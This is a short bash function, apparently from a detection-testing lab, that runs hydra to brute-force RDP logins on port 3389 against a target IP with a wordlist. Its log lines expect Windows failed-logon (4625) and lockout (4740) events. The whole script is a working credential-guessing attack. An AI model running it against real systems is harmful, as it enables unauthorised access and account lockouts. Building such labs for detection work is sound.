#!/usr/bin/env bash
# ĐƯỢC GỌI bởi run.sh. KHÔNG chạy trực tiếp.
run_rdp_bruteforce() {
  log "Variant rdp: bắt đầu brute force RDP (3389) tới $TARGET_IP, user=$TARGET_USER"
  hydra -l "$TARGET_USER" -P "$(dirname "${BASH_SOURCE[0]}")/../wordlist.txt" \
        -t 4 -w 2 -f \
        rdp://"$TARGET_IP" \
    | tee -a "${LAB_LOG_DIR}/bruteforce-rdp.log"
  log "Xong biến thể rdp. Mong đợi: Security 4625 hàng loạt, có thể kèm 4740 nếu đạt ngưỡng khóa."
}
